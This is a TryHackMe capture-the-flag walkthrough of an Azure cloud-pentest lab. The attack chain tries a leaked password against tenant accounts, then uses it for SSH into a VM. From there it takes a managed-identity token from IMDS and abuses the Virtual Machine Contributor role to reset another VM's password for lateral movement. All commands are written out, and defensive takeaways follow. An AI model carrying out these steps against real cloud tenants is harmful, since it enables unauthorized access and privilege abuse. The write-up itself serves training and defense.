# TryHackMe — Azure: Hoppity Hop

> A cloud-pentest challenge: all you're handed is one compromised password and an Azure tenant. The "hop" chain is the textbook Azure attack: **a credential → a VM with a managed identity → RBAC role abuse → lateral movement** to a second VM and the flag. No tenant changes, just identity pivoting.

## Scenario

- Compromised password found during recon: `WhereIsMyMind$#@!`
- You don't know which identity it belongs to or what it can access.
- An observer/portal account (`vmlab-xxxxxxxx@…onmicrosoft.com`, with its own password + Temporary Access Pass) is provided only to deploy and watch the lab.

> ROE note: the tenant is shared — don't create or modify **Entra** users. The password reset later is on a **local Linux VM account** via the intended VMAccess path, which is the solution, not a directory change.

## Recon — whose password is it?

First instinct is to spray the password across tenant users. Log into the **Azure Portal** as the `vmlab` observer account (use the **Temporary Access Pass** — it satisfies MFA where `-u/-p` can't), then **Microsoft Entra ID → Users**.

The members (`ariz.soriano@`, `marcus@`, `thmrecovery@`) all reject the password:

```bash
az login -u 'marcus@<tenant>.onmicrosoft.com' -p 'WhereIsMyMind$#@!' --allow-no-subscriptions
# AADSTS50126: invalid username or password
```

Dead end — and that's the lesson: **the password isn't a tenant login at all.** Deploy the lab (Actions → Deploy Lab) and check **Virtual machines**: two Linux VMs appear, `LinuxVM` and `LinuxVM1`, each with a public IP. The compromised password is the **SSH** password for the default `azureuser` on `LinuxVM`.

```bash
ssh azureuser@<LinuxVM-public-ip>
# password: WhereIsMyMind$#@!
```

## Hop 1 — abuse the VM's managed identity

The VM has a **system-assigned managed identity**. From inside the VM, IMDS hands out a management-plane token with no secret required:

```bash
curl -s -H Metadata:true \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | head -c 200
# {"access_token":"eyJ0eXAiOiJKV1Qi...   <- identity is attached
```

Install the CLI and log in **as the identity**:

```bash
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
az login --identity
```

## Enumerate — what can the identity do?

```bash
RG=rg-vmlab-xxxxxxxx
SUB=$(az account show --query id -o tsv)

az vm list -g $RG -o table                                   # LinuxVM, LinuxVM1
PID=$(az vm identity show -g $RG -n LinuxVM --query principalId -o tsv)
az role assignment list --assignee "$PID" --all -o table
az vm show -g $RG -n LinuxVM1 --query osProfile.adminUsername -o tsv   # -> tyler
```

Role assignments:

| Role | Scope |
|---|---|
| **Virtual Machine Contributor** | `…/virtualMachines/LinuxVM1` |
| Reader | the resource group |

**Virtual Machine Contributor on LinuxVM1** is the whole game. That role can deploy VM extensions, and the **VMAccessForLinux** extension resets any local user's password — i.e. code/credential control over a VM you were never given a login to.

## Hop 2 — reset a password via VMAccess → lateral move

```bash
az vm user update -u tyler -p 'Hoppity_Hop123!' -n LinuxVM1 -g $RG
# "provisioningState": "Succeeded"  (deploys the enablevmaccess / VMAccessForLinux extension)
```

Then SSH into the second VM as the admin user and read the flag:

```bash
ssh tyler@<LinuxVM1-public-ip>
# password: Hoppity_Hop123!
cat /home/tyler/flag.txt
# THM{...}
```

## The attack path, end to end

```
compromised password
      │  (SSH)
      ▼
LinuxVM  ──►  system-assigned managed identity  ──►  IMDS token  ──►  az login --identity
                                                                           │
                                   Virtual Machine Contributor on LinuxVM1 │
                                                                           ▼
                                   az vm user update (VMAccess) resets tyler's password
                                                                           │  (SSH)
                                                                           ▼
                                                                    LinuxVM1 → flag.txt
```

## Takeaways

- **A managed identity is a credential you don't have to steal.** Any code running on the VM (so anyone who can SSH in) can mint management-plane tokens from IMDS and act as that identity. Treat VM compromise as identity compromise.
- **Virtual Machine Contributor ≈ root on the VM.** It doesn't grant a login, but it grants VM *extensions* and *run-command* — both run as root and both can reset local passwords. Scope it tightly; it is not a "read-only-ish" role.
- **Scope RBAC to the resource, not the resource group**, and prefer no standing roles on compute identities at all. Here the identity's single over-broad assignment was the entire attack path.
- **Detection** lives in the control plane: watch for `az login --identity` token issuance from unexpected VMs and for `VMAccess`/`RunCommand` extension deployments — those are the loud, abusable actions.
- The compromised password being a *VM* login rather than a *tenant* login is the room's misdirection — always confirm **what** a credential authenticates to before spraying it at Entra.
